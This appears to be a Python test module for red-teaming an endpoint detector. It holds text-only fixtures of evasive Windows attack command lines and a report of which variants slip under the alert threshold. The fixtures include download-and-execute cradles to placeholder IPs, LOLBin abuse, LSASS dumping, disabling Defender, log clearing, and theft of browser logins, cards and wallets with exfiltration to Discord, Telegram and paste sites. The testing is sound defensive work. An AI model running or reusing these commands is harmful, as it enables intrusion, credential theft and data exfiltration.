"""Red-team the detector: evasive variants of attack command lines. TEXT ONLY; nothing is executed.

Each variant keeps the attacker's goal but changes the syntax (prefix style, aliases, alternate binaries,
registry/CIM equivalents, renamed tools) to see what slips under the alert threshold. Written BEFORE any fixes,
so the first run measures real gaps. Later variants ("unseen") were written AFTER the fixes, to check that the
fixes generalize instead of just matching the strings they were built from.
"""
from . import ALERT
from .fixtures import P, C, b64, SYS32
from .rules import analyze_snapshot

ENC = b64("IEX (New-Object Net.WebClient).DownloadString('http://203.0.113.5/a.ps1')")
U = "C:\\Users\\u"


def V(id, goal, operator, procs, conns=(), batch="initial"):
    return {"id": id, "goal": goal, "operator": operator, "batch": batch,
            "snapshot": {"processes": procs, "connections": list(conns), "autoruns": []}}


def ps(cmd):
    return [P("powershell.exe", "powershell.exe " + cmd)]


def build():
    v = []
    a = v.append
    # ---- execution / download
    a(V("E01", "encoded PowerShell", "slash parameter prefix", ps(f"/nop /w hidden /enc {ENC}")))
    a(V("E02", "encoded PowerShell", "numeric window style + short flag", ps(f"-w 1 -e {ENC}")))
    a(V("E03", "download cradle", "curl alias piped to iex", ps("-c \"curl http://203.0.113.5/a.ps1 | iex\"")))
    a(V("E04", "encoded PowerShell", "ScriptBlock + FromBase64String instead of -enc",
        ps(f"-c \"[ScriptBlock]::Create([Text.Encoding]::Unicode.GetString([Convert]::FromBase64String('{ENC}'))).Invoke()\"")))
    a(V("E05", "download cradle", "IEX hidden behind & and $ShellId",
        ps("-c \"&($ShellId[1]+$ShellId[13]+'x') ((New-Object Net.WebClient).DownloadString('http://203.0.113.5/a'))\"")))
    a(V("E06", "download + run", "DownloadFile then Start-Process",
        ps("-c \"(New-Object Net.WebClient).DownloadFile('http://203.0.113.5/a.exe','C:\\Users\\Public\\a.exe'); Start-Process C:\\Users\\Public\\a.exe\"")))
    a(V("E07", "certutil download", "slash flags", [P("certutil.exe", "certutil /urlcache /split /f http://198.51.100.7/a.exe a.exe")]))
    a(V("E08", "download", "WebDAV UNC path instead of http", [P("cmd.exe", "cmd.exe /c copy \\\\198.51.100.7@SSL\\DavWWWRoot\\a.exe %TEMP%\\a.exe")]))
    a(V("E09", "BITS download", "create/addfile/resume instead of /transfer",
        [P("bitsadmin.exe", "bitsadmin /create j & bitsadmin /addfile j http://198.51.100.7/a.exe C:\\Users\\Public\\a.exe & bitsadmin /resume j")]))
    a(V("E10", "regsvr32 scriptlet", "dash flags, no scrobj.dll", [P("regsvr32.exe", "regsvr32 -s -i:http://198.51.100.7/a.sct C:\\Users\\Public\\x.dll")]))
    a(V("E11", "mshta", "UNC path instead of URL", [P("mshta.exe", "mshta \\\\198.51.100.7\\share\\a.hta")]))
    a(V("E12", "mshta", "mixed case javascript: (control)", [P("mshta.exe", "MSHTA.EXE JavaScript:a=GetObject(\"script:http://198.51.100.7/a.sct\").Exec();close();")]))
    a(V("E13", "rundll32 proxy", "url.dll FileProtocolHandler", [P("rundll32.exe", "rundll32 url.dll,FileProtocolHandler http://198.51.100.7/a.exe")]))
    a(V("E14", "WMI exec", "path win32_process alias", [P("wmic.exe", "wmic path win32_process call create \"cmd /c calc\"")]))
    a(V("E15", "WMI XSL script", "remote /format stylesheet", [P("wmic.exe", "wmic os get /format:\"http://198.51.100.7/a.xsl\"")]))
    a(V("E16", "msiexec remote", "dash flag", [P("msiexec.exe", "msiexec -q -i http://198.51.100.7/a.msi")]))
    a(V("E35", "curl download", "no file extension in URL, saved to Public",
        [P("curl.exe", "curl.exe -o C:\\Users\\Public\\a.exe http://198.51.100.7/download?id=1")]))
    # ---- remote access / masquerading
    a(V("E17", "remote-access tool", "renamed AnyDesk in Downloads",
        [P("chrome_update.exe", path=f"{U}\\Downloads\\chrome_update.exe", sig="NotSigned", orig="AnyDesk.exe")]))
    a(V("E18", "remote-access tool", "signed AnyDesk from Temp (control)", [P("AnyDesk.exe", path=f"{U}\\AppData\\Local\\Temp\\AnyDesk.exe")]))
    a(V("E19", "masquerade", "Cyrillic homoglyph in svchost", [P("sv\u0441host.exe", path=SYS32 + "sv\u0441host.exe", sig="NotSigned")]))
    a(V("E20", "masquerade", "svchost in C:\\Windows\\Temp", [P("svchost.exe", path="C:\\Windows\\Temp\\svchost.exe", sig="NotSigned")]))
    cmd = P("cmd.exe")
    a(V("E33", "reverse shell", "IPv4-mapped IPv6 peer", [cmd], [C(cmd["pid"], "::ffff:198.51.100.9", 4444)]))
    up = P("updater.exe", path="C:\\Program Files\\Updater\\updater.exe")
    a(V("E47", "C2 over Tor", "signed program on a Tor relay port", [up], [C(up["pid"], "198.51.100.9", 9001)]))
    # ---- persistence / evasion via PowerShell, registry and CIM instead of the classic tools
    a(V("E21", "Run-key persistence", "Set-ItemProperty instead of reg add",
        ps("Set-ItemProperty -Path HKCU:\\Software\\Microsoft\\Windows\\CurrentVersion\\Run -Name x -Value C:\\Users\\Public\\x.exe")))
    a(V("E22", "scheduled task", "Register-ScheduledTask instead of schtasks",
        ps("Register-ScheduledTask -TaskName u -Action (New-ScheduledTaskAction -Execute powershell.exe -Argument '-w hidden -c iex(gc C:\\Users\\Public\\a.txt)')")))
    a(V("E23", "service persistence", "New-Service instead of sc create", ps("New-Service -Name x -BinaryPathName C:\\Users\\Public\\x.exe")))
    a(V("E24", "disable Defender", "policy registry value instead of Set-MpPreference",
        [P("reg.exe", "reg add \"HKLM\\SOFTWARE\\Policies\\Microsoft\\Windows Defender\" /v DisableAntiSpyware /t REG_DWORD /d 1 /f")]))
    a(V("E25", "clear logs", "wevtutil long form", [P("wevtutil.exe", "wevtutil.exe clear-log Security")]))
    a(V("E26", "delete shadow copies", "CIM instead of vssadmin", ps("Get-CimInstance Win32_ShadowCopy | Remove-CimInstance")))
    a(V("E27", "LSASS dump", "padded comsvcs ordinal", [P("rundll32.exe", "rundll32 C:\\Windows\\System32\\comsvcs.dll #+0000024 624 C:\\Temp\\l.dmp full")]))
    a(V("E28", "new local user", "New-LocalUser instead of net user", ps("New-LocalUser -Name hacker -Password $p")))
    a(V("E29", "enable RDP", "Set-ItemProperty instead of reg add",
        ps("Set-ItemProperty -Path 'HKLM:\\System\\CurrentControlSet\\Control\\Terminal Server' -Name fDenyTSConnections -Value 0")))
    a(V("E30", "new local user", "net1 + upper-case /ADD (control)", [P("net1.exe", "net1 user hacker P@ss1 /ADD", path=SYS32 + "net1.exe")]))
    # ---- data theft: cards, logins, wallets, documents, exfiltration
    a(V("E37", "steal browser logins", "copy Chrome Login Data",
        [P("cmd.exe", "cmd /c copy \"%LOCALAPPDATA%\\Google\\Chrome\\User Data\\Default\\Login Data\" C:\\Users\\Public\\ld.db")]))
    a(V("E38", "steal saved cards", "copy Edge Web Data (stored card numbers)",
        ps("Copy-Item \"$env:LOCALAPPDATA\\Microsoft\\Edge\\User Data\\Default\\Web Data\" $env:TEMP\\w.db")))
    a(V("E48", "steal browser logins", "query Login Data with sqlite3",
        [P("sqlite3.exe", "sqlite3.exe \"C:\\Users\\u\\AppData\\Local\\Google\\Chrome\\User Data\\Default\\Login Data\" \"select origin_url,username_value from logins\"",
           path="C:\\Users\\Public\\sqlite3.exe", sig="NotSigned")]))
    a(V("E46", "steal crypto wallet", "xcopy Exodus wallet", [P("xcopy.exe", "xcopy \"%APPDATA%\\Exodus\\exodus.wallet\" C:\\Users\\Public\\w /s", path=SYS32 + "xcopy.exe")]))
    a(V("E39", "stage documents", "password-protected archive into Public",
        [P("7z.exe", "7z.exe a -pS3cret C:\\Users\\Public\\d.7z C:\\Users\\u\\Documents\\*", path="C:\\Program Files\\7-Zip\\7z.exe")]))
    a(V("E40", "collect documents", "recursive sweep for office files and password vaults",
        ps("Get-ChildItem C:\\Users -Recurse -Include *.docx,*.xlsx,*.pdf,*.kdbx | Copy-Item -Destination C:\\Users\\Public\\s")))
    a(V("E36", "exfiltrate", "curl upload to a Discord webhook",
        [P("curl.exe", "curl -F \"file=@C:\\Users\\u\\Documents\\passwords.xlsx\" https://discord.com/api/webhooks/1/x")]))
    a(V("E42", "exfiltrate", "Telegram bot upload from PowerShell",
        ps("Invoke-RestMethod -Uri https://api.telegram.org/bot123/sendDocument -Method Post -InFile C:\\Users\\Public\\d.7z")))
    a(V("E41", "exfiltrate", "rclone to cloud storage", [P("rclone.exe", "rclone.exe copy C:\\Users\\u\\Documents remote:bucket", path=f"{U}\\AppData\\Local\\Temp\\rclone.exe", sig="NotSigned")]))
    a(V("E44", "keylogging", "GetAsyncKeyState from PowerShell", ps("-c \"Add-Type -MemberDefinition '[DllImport(\\\"user32.dll\\\")] public static extern short GetAsyncKeyState(int k);' -Name K -Namespace W\"")))
    a(V("E45", "screen capture", "CopyFromScreen from PowerShell", ps("-c \"$b=New-Object Drawing.Bitmap 1920,1080; [Drawing.Graphics]::FromImage($b).CopyFromScreen(0,0,0,0,$b.Size)\"")))
    a(V("E43", "download cradle", "decimal-encoded IP in URL (control)", ps("-c \"IEX(New-Object Net.WebClient).DownloadString('http://3325256713/a')\"")))
    return v


def unseen():
    """Written after the fixes: same goals, wording not used while fixing."""
    v = []
    a = v.append
    a(V("U01", "encoded PowerShell", "slash prefix + -ec", ps(f"/ec {ENC}"), batch="unseen"))
    a(V("U02", "download + run", "Invoke-WebRequest to AppData then Start-Process",
        ps("-c \"iwr http://203.0.113.5/p -OutFile $env:APPDATA\\p.exe; Start-Process $env:APPDATA\\p.exe\""), batch="unseen"))
    a(V("U03", "steal saved cards", "Firefox formhistory + key4.db via robocopy",
        [P("robocopy.exe", "robocopy \"%APPDATA%\\Mozilla\\Firefox\\Profiles\\x.default\" C:\\Users\\Public\\f key4.db logins.json", path=SYS32 + "robocopy.exe")], batch="unseen"))
    a(V("U04", "exfiltrate", "transfer.sh upload with curl -T", [P("curl.exe", "curl -T C:\\Users\\Public\\d.7z https://transfer.sh/d.7z")], batch="unseen"))
    a(V("U05", "Run-key persistence", "New-ItemProperty on RunOnce", ps("New-ItemProperty -Path HKCU:\\Software\\Microsoft\\Windows\\CurrentVersion\\RunOnce -Name y -Value C:\\Users\\Public\\y.exe"), batch="unseen"))
    a(V("U06", "remote-access tool", "renamed RustDesk, original name kept",
        [P("svc_helper.exe", path=f"{U}\\AppData\\Roaming\\svc_helper.exe", sig="NotSigned", orig="rustdesk.exe")], batch="unseen"))
    a(V("U07", "steal credentials", "Windows Credential Manager vault files",
        [P("cmd.exe", "cmd /c copy %APPDATA%\\Microsoft\\Credentials\\* C:\\Users\\Public\\c\\")], batch="unseen"))
    a(V("U08", "exfiltrate", "WebClient.UploadFile to a paste site", ps("-c \"(New-Object Net.WebClient).UploadFile('https://pastebin.com/api', 'C:\\Users\\Public\\d.7z')\""), batch="unseen"))
    a(V("U09", "WMI exec", "wmic with /node and path alias", [P("wmic.exe", "wmic /node:10.0.0.5 path win32_process call create calc")], batch="unseen"))
    a(V("U10", "keylogging", "SetWindowsHookEx from PowerShell", ps("-c \"Add-Type 'public class H{[DllImport(\\\"user32.dll\\\")]public static extern IntPtr SetWindowsHookEx(int a,IntPtr b,IntPtr c,uint d);}'\""), batch="unseen"))
    return v


def run(variants=None, threshold=ALERT):
    rows = []
    for x in variants if variants is not None else build():
        fs = analyze_snapshot(x["snapshot"])
        top = fs[0] if fs else None
        rows.append({"id": x["id"], "goal": x["goal"], "operator": x["operator"], "batch": x["batch"],
                     "score": top.score if top else 0, "top": f"{top.rule} ({top.score})" if top else "-",
                     "evaded": (top.score if top else 0) < threshold})
    return rows


def report(rows):
    ev = [r for r in rows if r["evaded"]]
    L = [f"variants: {len(rows)}, evaded the alert threshold ({ALERT}): {len(ev)} ({len(ev) / len(rows):.0%})", "",
         "| id | goal | technique variation | top finding |", "|---|---|---|---|"]
    L += [f"| {r['id']} | {r['goal']} | {r['operator']} | {r['top']} |" for r in ev]
    return "\n".join(L)
